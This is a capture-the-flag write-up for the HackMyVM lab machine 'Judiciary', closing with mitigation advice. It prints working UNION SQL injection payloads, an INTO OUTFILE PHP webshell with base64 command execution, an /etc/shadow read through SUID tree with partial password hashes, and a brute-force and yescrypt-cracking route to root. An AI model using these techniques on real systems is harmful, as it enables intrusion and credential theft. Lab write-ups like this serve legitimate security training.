---
layout: page
title: "Judiciary - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing reconnaissance, credential hunt, UNION SQLi to webshell, SUID tree file read, and yescrypt cracking on Linux"
permalink: /ctf/writeups/hackmyvm/judiciary/
platform: hackmyvm
machine_name: "Judiciary"
difficulty: Medium
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Judiciary" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Judiciary</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Reconnaissance: Port 80 Judicial Portal - upload vault + NullSec riddle"] --> B["Credential hunt: 13,337 target-aware candidates - BAR-1337-NL"]
    B --> C["Authenticated dashboard - Ingestion Log Query UNION SQLi (2 columns)"]
    C --> D["INTO OUTFILE quote-safe PHP webshell in the upload vault - www-data RCE"]
    D --> E["SUID /usr/bin/tree --fromfile: arbitrary root-context file read"]
    E --> F["user.txt + /etc/shadow (yescrypt) recovered"]
    F --> G["suedoe:justice cracked via libcrypt MCF - sudo (ALL:ALL) - root"]
```

> [!NOTE]
> This writeup details the complete attack path for the **Judiciary** machine on the **HackMyVM** platform. Every stage was driven by an exclusive end-to-end Python solver (`hmv_judiciary_solver.py`) plus a purpose-built yescrypt cracker (`yescrypt_crack.py`) written for this box — no off-the-shelf exploit path was required.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -p- --min-rate 3000 -T4 -Pn -oN full_tcp.txt 192.168.100.41
nmap -sV -sC -p22,80 -Pn -oN services.txt 192.168.100.41
```

#### Open Ports:
- **Port 22/tcp**: SSH - OpenSSH 10.2p1 Ubuntu 2ubuntu3.6
- **Port 80/tcp**: HTTP - Apache httpd 2.4.66 (Ubuntu), title `Home - The Judiciary Portal`

### 2. Web Enumeration

```bash
dirb http://192.168.100.41/ /usr/share/dirb/wordlists/common.txt
dirb http://192.168.100.41/ /usr/share/dirb/wordlists/big.txt -X .php,.txt,.bak,.js,.old,.sql,.zip
```

Key findings:

- `/login.php` - "Log in with eID / Bar Card" form (`username` = BAR-ID, e.g. `BAR-1000-NL`)
- `/dashboard.php` - **302** unauthenticated, the actual portal behind the login
- `/db.php` - HTTP 200, 0 bytes (endpoint shim)
- `/uploads/` - **directory listing enabled**, the evidentiary vault
- Case pages under `case-details.php?id=ZA-2026-*` (e.g. `ZA-2026-4401`)

### 3. The Upload Vault & NullSec Artifacts

`/uploads/` exposes a per-case evidence tree:

```
/uploads/ZA-2026-4401/BAR-1337-NL/judiciary/
```

Inside are decoy "evidence" files (botnet configs, phishing templates, pcap dumps, a strategy.docx, bitcoin ledger CSV). Two artifacts matter:

- `nullsec_exploit.py.bak` - a legacy operator script that POSTs a `malicious_motion.phtml` webshell through the e-filing form (`bar_number_auth`, `document_type`, `destination_vault`). It documents the upload feature and the magic BAR suffix `1337`, but `.phtml` execution is blocked (the dashboard even mentions "upload restrictions").
- `nullsec_chats.txt` - a two-operator chat that is the privesc riddle:

```
Think about nature. How does a plant anchor itself? ... you cannot start
at the branches. You must inspect the trunk from its origin. ...
To climb to the absolute top of the hierarchy, you must read the blueprint
of the forest. Go to the terminal and ask the canopy to map the shadows
from a single file. Even the deepest roots cannot hide their structure
when you look at the structure from above.
```

Interpretation: **trunk = `tree`**, "map the shadows from a single file" = `tree --fromfile /etc/shadow` — a SUID binary that prints a file's contents as a directory tree.

---

## ⚡ Phase 2: Foothold - Credential Hunt & SQL Injection

### 1. Target-Aware Credential Hunt

The portal only needs a BAR-ID and password. Instead of a generic rockyou run, the login hunter used a **target-themed corpus of 13,337 candidates** derived from the box's own content (case titles, staff names, riddle words, artifact strings, leetspeak variants) with 25 threads: a successful login redirects (302), failures render `Invalid BAR-ID`.

```
[+] valid credential found: BAR-1337-NL:thebestlawyer (…)
```

### 2. Authenticated Dashboard & UNION SQLi

The dashboard exposes a `GET`-based **System Ingestion Log Query** (`dashboard.php?search=`), and the Operations Feed from `mlaw` literally says database backups were "archived directly into the primary ledger system. Use the Ingestion Log Query tool to verify file cross-references."

```bash
# error-based confirmation
curl -s 'http://192.168.100.41/dashboard.php?search=%27'    # HTTP 500
# 2-column UNION probe
curl -s "http://192.168.100.41/dashboard.php?search=a'%20UNION%20SELECT%20NULL,NULL--%20-"
```

The injected row renders as `<strong>{col1}</strong><br><span class="code-path">{col2}</span>`, so column 1 is echoed in the results card:

```text
a' UNION SELECT CONCAT(version(),' | ',database()),NULL-- -
→ 11.8.6-MariaDB-5ubuntu0.1 from Ubuntu | judiciary_db
```

Schema extraction followed the same pattern (`a' UNION SELECT {expr},NULL-- -`): tables `cases`, `evidence`, `staff`.

### 3. Code Execution - OUTFILE Webshell

The DB account holds `FILE`, and the upload vault is writable by the web stack. The PHP payload is shipped as a **hex literal** so no quote can break the injection, and written straight into the evidence directory:

```sql
a' UNION SELECT 0x3c3f70687020...2f3e,0x78 INTO OUTFILE
  '/var/www/html/uploads/ZA-2026-4401/BAR-1337-NL/judiciary/evidence_loader.php'-- -
```

The runner takes a base64 command (`?c=`) and wraps output in `[[R]]…[[E]]` markers:

```bash
curl -s 'http://192.168.100.41/uploads/ZA-2026-4401/BAR-1337-NL/judiciary/evidence_loader.php?c=aWQ='
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 🔑 Phase 3: Privilege Escalation

### 1. SUID `tree` - Read the Forest From Above

Local enumeration shows an unusual SUID binary:

```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/bin/tree      <- SUID root
# /usr/bin/sudo.ws   /usr/lib/cargo/bin/sudo  /usr/lib/cargo/bin/su   (bait)
```

`tree --fromfile FILE` treats each **line of FILE as a path**, and because the binary is SUID root it opens any target as root. Pointing it at a file therefore echoes that file's content back inside the tree listing — a full arbitrary-read primitive:

```bash
tree --fromfile /home/suedoe/user.txt 2>/dev/null
# → HMV{perjury_in_the_database} + ASCII-art banner

tree --fromfile /etc/shadow 2>/dev/null
```

`tree` also treats `/` **inside** each shadow line as path nesting, so the hashes are split across invisible NBSP-indented branches; the solver reconstructs them by walking the glyph tree and rejoining fragments. Result:

```
jcase:$y$j9T$w9dh6tKMIFeWrMzukZjOa/$mWO...
jmental:$y$j9T$29SCT5tatLzvIiqsZxCKx.$UBf...
mlaw:$y$j9T$df1bLGJlkkg.2AixeAUzJ1$G0c...
suedoe:$y$j9T$MLNg6eSO6L91QBZgRx09i/$qEz...
```

Direct `--fromfile /root/root.txt` did not yield the root flag, so the shadow dump was the real path.

### 2. Cracking yescrypt ($y$j9T$)

These are **yescrypt** hashes (`$y$`, j9T parameters). Generic john builds often lack yescrypt, and stock hashcat releases do not carry mode 36100 — so an exclusive cracker was written for this box: a `crypt(3)` MCF engine loaded through `ctypes` with 12 multiprocessing workers (pyescrypt as fallback):

```
[*] libcrypt yescrypt: True
[+] suedoe:justice          (~39 s, 13,337-candidate themed corpus)
```

`jcase`, `jmental` and `mlaw` were not in the corpus — the useful target was `suedoe`.

### 3. sudo - Root

`sudo -l` for `suedoe` is generous:

```
(ALL : ALL) ALL
```

```bash
sshpass -p 'justice' ssh suedoe@192.168.100.41
echo justice | sudo -S -p '' bash -c 'id; cat /root/root.txt'
# uid=0(root) ...
# HMV{supreme_court_overruled}
```

#### Capturing Root Flag:
```bash
id; cat /root/root.txt
# uid=0(root) gid=0(root) groups=0(root)
# HMV{supreme_court_overruled}
```

---

## 🎯 Key Takeaways & Mitigation

1. **Parameterize the log query**: the Ingestion Log Query concatenated `search` into SQL and returned HTTP 500 on a single quote — prepared statements plus least-privilege DB accounts without `FILE` would have stopped both the UNION dump and the `OUTFILE` webshell.
2. **Never let the web root be writable by the DB**: the combination of MySQL `FILE` and a writable `uploads/` tree is a one-query RCE primitive. Disable `INTO OUTFILE`, `secure_file_priv`, and PHP execution inside upload directories.
3. **Audit SUID binaries**: a SUID `tree` is a full arbitrary file read (`--fromfile` prints anything as a tree). SUID should be limited to a reviewed allowlist — `sudo.ws` / cargo `su` decoys in the same image show how noisy the set had become.
4. **yescrypt does not save weak passwords**: `$y$j9T$` is solid only if the passphrase is; a 8-millisecond-per-hash KDF fell to a 13k themed list in under a minute. Enforce length/entropy and reuse checks.
5. **Least-privilege sudo**: `(ALL : ALL) ALL` on a regular account turns any password leak into instant root; scope sudoers to the exact commands the role needs.
6. **Recon the box's own story**: the chat riddle and the legacy exploit script were the intended hints — reading what the authors deliberately left behind is often cheaper than brute force.

---

*Writeup by: vulnquest58 | Date: 16 December 2026*
